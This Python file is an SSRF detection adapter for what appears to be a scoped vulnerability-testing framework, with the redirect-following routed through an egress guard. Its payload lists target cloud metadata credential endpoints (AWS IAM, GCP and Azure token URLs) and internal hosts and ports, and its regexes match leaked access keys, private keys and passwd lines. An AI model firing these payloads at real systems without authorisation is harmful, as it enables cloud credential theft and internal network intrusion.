from __future__ import annotations

import ipaddress
import logging
import re
import urllib.parse
from typing import Any

from framework.adapters.vuln_base import VulnTestAdapter, VulnTestResult
from framework.governance.egress_guard import EgressBlocked
from framework.governance.request_guard import (
    OutOfScopeError,
    get_request_guard,
    guarded_httpx_client,
)

logger = logging.getLogger(__name__)

CLOUD_METADATA_URLS: dict[str, list[str]] = {
    "aws": [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    ],
    "gcp": [
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://169.254.169.254/computeMetadata/v1/",
    ],
    "azure": [
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    ],
    "alibaba": [
        "http://100.100.100.200/latest/meta-data/",
        "http://100.100.100.200/latest/user-data/",
    ],
    "oracle": [
        "http://169.254.169.254/opc/v1/instance/",
    ],
}

CLOUD_METADATA_PAYLOADS: list[str] = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/computeMetadata/v1/",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://100.100.100.200/latest/meta-data/",
    "http://169.254.169.254/opc/v1/instance/",
]

INTERNAL_IP_PAYLOADS: list[str] = [
    "http://127.0.0.1:80",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:443",
    "http://localhost:80",
    "http://localhost:8080",
    "http://0.0.0.0:80",
    "http://[::1]:80",
    "http://10.0.0.1:80",
    "http://172.16.0.1:80",
    "http://192.168.1.1:80",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
]

INTERNAL_NETWORK_PAYLOADS: list[str] = [
    "http://10.0.0.1",
    "http://10.0.0.1:22",
    "http://10.0.0.1:80",
    "http://10.0.0.1:443",
    "http://172.16.0.1",
    "http://172.16.0.1:22",
    "http://172.16.0.1:80",
    "http://192.168.1.1",
    "http://192.168.1.1:80",
    "http://192.168.1.1:443",
]

DNS_REBINDING_PAYLOADS: list[str] = [
    "http://127.0.0.1.nip.io:80",
    "http://127.0.0.1.xip.io:80",
]

SSRF_REDIRECT_PARAMS = [
    "url", "next", "redirect", "redirect_uri", "redirect_url",
    "return", "return_to", "return_url", "go", "target",
    "view", "dest", "destination", "out", "continue",
    "callback", "referer", "referrer", "back", "to",
    "link", "action", "page", "site", "path",
    "src", "source", "load", "file", "image", "img",
    "data", "host", "endpoint", "proxy", "fetch",
]

CLOUD_METADATA_PATTERNS: dict[str, list[re.Pattern[str]]] = {
    "aws": [
        re.compile(r"ami-id|instance-id|instance-type|local-ipv4|public-ipv4|iam/", re.I),
        re.compile(r"Code|AccessKeyId|SecretAccessKey|Token", re.I),
    ],
    "gcp": [
        re.compile(r"computeMetadata|project/project-id|instance/name|instance/zone", re.I),
        re.compile(r"access_token|client_email|private_key", re.I),
    ],
    "azure": [
        re.compile(r"azEnvironment|compute/location|compute/name|compute/vmId", re.I),
        re.compile(r"access_token|expires_in|resource", re.I),
    ],
    "alibaba": [
        re.compile(r"instance-id|region-id|zone-id|vpc-id", re.I),
    ],
    "oracle": [
        re.compile(r"canonicalRegionName|compartmentId|displayName|id", re.I),
    ],
}

INTERNAL_RESPONSE_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"<title>.*(?:apache|nginx|iis|tomcat|jetty)</title>", re.I),
    re.compile(r"<h1>It works", re.I),
    re.compile(r"<h1>Welcome to nginx", re.I),
    re.compile(r"WordPress.*Installation|Drupal|phpMyAdmin", re.I),
    re.compile(r"root:.*:0:0:|daemon:.*:1:1:", re.I),
    re.compile(r"<!DOCTYPE html>", re.I),
]

PORT_OPEN_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"SSH-2\.0", re.I),
    re.compile(r"220.*SMTP|250.*SMTP", re.I),
    re.compile(r"<h1>It works", re.I),
    re.compile(r"<html.*>", re.I),
    re.compile(r"<!DOCTYPE html", re.I),
]


class SSRFAdapter(VulnTestAdapter):
    capability_id = "ssrf_detection"
    tool_name = "ssrf"
    description = "SSRF detection via cloud metadata, internal network, redirect chains, and DNS rebinding"

    def _run_tests(self, target: str, timeout: int = 120, **kwargs: Any) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        params = self._get_params_dict(target)
        test_params = [k for k in params if k.lower() in SSRF_REDIRECT_PARAMS]

        if not test_params:
            test_params = list(params.keys())[:3]

        for param_name in test_params:
            logger.info("SSRF: testing parameter %s on %s", param_name, target)
            result = self._test_cloud_metadata(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_internal_network(target, param_name)
            if result:
                results.append(result)

            result = self._test_dns_rebinding(target, param_name)
            if result:
                results.append(result)

        return results

    def _run_passive_tests(self, target: str, artifacts: list[dict[str, Any]], timeout: int = 120) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        for artifact in artifacts:
            body = artifact.get("response", "")
            if not body:
                continue
            
            # Check Cloud Metadata
            provider = self._detect_cloud_provider(body)
            if provider:
                results.append(VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="SSRF (Cloud Metadata)",
                    payload="N/A (Passive)",
                    parameter="unknown",
                    evidence=[{
                        "type": "cloud_metadata_detected",
                        "provider": provider,
                        "body_snippet": body[:500],
                    }],
                    confidence=0.9,
                    severity="critical",
                    request="Passive Analysis",
                    response=body[:2000],
                    status_code=artifact.get("status_code", 200),
                ))
                continue

            # Check Internal Response Patterns
            for pattern in INTERNAL_RESPONSE_PATTERNS:
                if pattern.search(body):
                    results.append(VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="SSRF (Internal Network)",
                        payload="N/A (Passive)",
                        parameter="unknown",
                        evidence=[{
                            "type": "internal_response_indicator",
                            "pattern": pattern.pattern,
                            "body_snippet": body[:500],
                        }],
                        confidence=0.7,
                        severity="high",
                        request="Passive Analysis",
                        response=body[:2000],
                        status_code=artifact.get("status_code", 200),
                    ))
                    break
        return results

    def _extract_params(self, target: str) -> dict[str, str]:
        return super()._extract_params(target, fallback={"url": "http://example.com"}, param_filter=SSRF_REDIRECT_PARAMS)

    def _build_test_url(self, base_url: str, param_name: str, payload: str) -> str:
        parsed = urllib.parse.urlparse(base_url)
        current = dict(urllib.parse.parse_qsl(parsed.query))
        if not current:
            current = {param_name: "http://example.com"}
        current[param_name] = payload
        new_query = urllib.parse.urlencode(current)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _detect_cloud_provider(self, body: str) -> str | None:
        for provider, patterns in CLOUD_METADATA_PATTERNS.items():
            for pattern in patterns:
                if pattern.search(body):
                    return provider
        return None

    def _test_cloud_metadata(self, target: str, param_name: str) -> VulnTestResult | None:
        for payload in CLOUD_METADATA_PAYLOADS:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, headers = self._make_request(test_url, timeout=min(self._timeout, 10))
            if status == 0 or status >= 400:
                continue

            if len(body) > 20:
                provider = self._detect_cloud_provider(body)
                evidence: list[dict[str, Any]] = [{
                    "type": "cloud_metadata",
                    "payload": payload,
                    "status": status,
                    "body_length": len(body),
                    "body_preview": body[:500],
                }]
                if provider:
                    evidence.append({
                        "type": "cloud_provider_identified",
                        "provider": provider,
                    })
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="SSRF (Cloud Metadata)",
                    payload=payload,
                    parameter=param_name,
                    evidence=evidence,
                    confidence=0.95 if provider else 0.85,
                    severity="critical",
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                    curl_command=curl,
                )

            for pattern in INTERNAL_RESPONSE_PATTERNS:
                if pattern.search(body):
                    curl = self._build_curl_command(test_url)
                    return VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="SSRF (Cloud Metadata)",
                        payload=payload,
                        parameter=param_name,
                        evidence=[{
                            "type": "internal_response",
                            "pattern": pattern.pattern,
                            "body_preview": body[:500],
                        }],
                        confidence=0.75,
                        severity="critical",
                        request=f"GET {test_url}",
                        response=body[:2000],
                        status_code=status,
                        curl_command=curl,
                    )
        return None

    def _test_internal_network(self, target: str, param_name: str) -> VulnTestResult | None:
        internal_payloads = INTERNAL_IP_PAYLOADS + INTERNAL_NETWORK_PAYLOADS

        baseline_url = self._build_test_url(target, param_name, "http://192.0.2.1:80")
        baseline_status, baseline_body, _ = self._make_request(baseline_url, timeout=5)
        baseline_len = len(baseline_body) if baseline_status != 0 else 0

        for payload in internal_payloads:
            test_url = self._build_test_url(target, param_name, payload)
            test_status, test_body, test_headers = self._make_request(test_url, timeout=min(self._timeout, 8))
            if test_status == 0:
                continue

            evidence: list[dict[str, Any]] = []
            is_vuln = False
            confidence = 0.5

            if len(test_body) > baseline_len + 100 or test_status != baseline_status:
                evidence.append({
                    "type": "response_diff",
                    "test_length": len(test_body),
                    "baseline_length": baseline_len,
                    "test_status": test_status,
                    "baseline_status": baseline_status,
                })
                is_vuln = True
                confidence = 0.7

            for pattern in PORT_OPEN_PATTERNS:
                if pattern.search(test_body):
                    evidence.append({
                        "type": "port_open_indicator",
                        "pattern": pattern.pattern,
                    })
                    is_vuln = True
                    confidence = max(confidence, 0.8)

            current_url = self._follow_redirects(test_url)
            if current_url and current_url != test_url:
                parsed_current = urllib.parse.urlparse(current_url)
                if self._is_private_ip(parsed_current.hostname or ""):
                    evidence.append({
                        "type": "redirect_to_internal",
                        "final_url": current_url,
                    })
                    is_vuln = True
                    confidence = max(confidence, 0.85)

            if is_vuln:
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="SSRF (Internal Network)",
                    payload=payload,
                    parameter=param_name,
                    evidence=evidence,
                    confidence=confidence,
                    severity="high",
                    request=f"GET {test_url}",
                    response=test_body[:2000],
                    status_code=test_status,
                    curl_command=curl,
                )
        return None

    def _test_dns_rebinding(self, target: str, param_name: str) -> VulnTestResult | None:
        for payload in DNS_REBINDING_PAYLOADS:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout, 8))
            if status == 0 or status >= 400:
                continue
            if len(body) > 50:
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="SSRF (DNS Rebinding)",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "dns_rebinding",
                        "payload": payload,
                        "status": status,
                        "body_length": len(body),
                        "body_preview": body[:500],
                    }],
                    confidence=0.7,
                    severity="high",
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                    curl_command=curl,
                )
        return None

    def _follow_redirects(self, url: str, max_follow: int = 5) -> str:
        """Follow redirect chains *through* the governance guard.

        Every hop is validated before it is sent, and the next hop is validated
        before a client is even opened.  An out-of-scope/private target is
        returned as evidence of the redirect — it is never connected to.
        """
        guard = get_request_guard()
        current = url
        for _ in range(max_follow):
            try:
                guard.check_url(current, "GET")
                with guarded_httpx_client(timeout=5, follow_redirects=False) as client:
                    resp = client.get(current, headers={"User-Agent": "Mozilla/5.0"})
                location = resp.headers.get("location", "")
                if resp.is_redirect and location:
                    current = urllib.parse.urljoin(current, location)
                    # Fail closed on the next hop before any socket is opened.
                    guard.check_url(current, "GET")
                    continue
                return str(resp.url)
            except (OutOfScopeError, EgressBlocked):
                logger.info("SSRF: redirect target refused by egress guard: %s", current)
                return current
            except Exception:
                return current
        return current

    @staticmethod
    def _is_private_ip(hostname: str) -> bool:
        try:
            addr = ipaddress.ip_address(hostname)
            return addr.is_private or addr.is_loopback
        except ValueError:
            return False
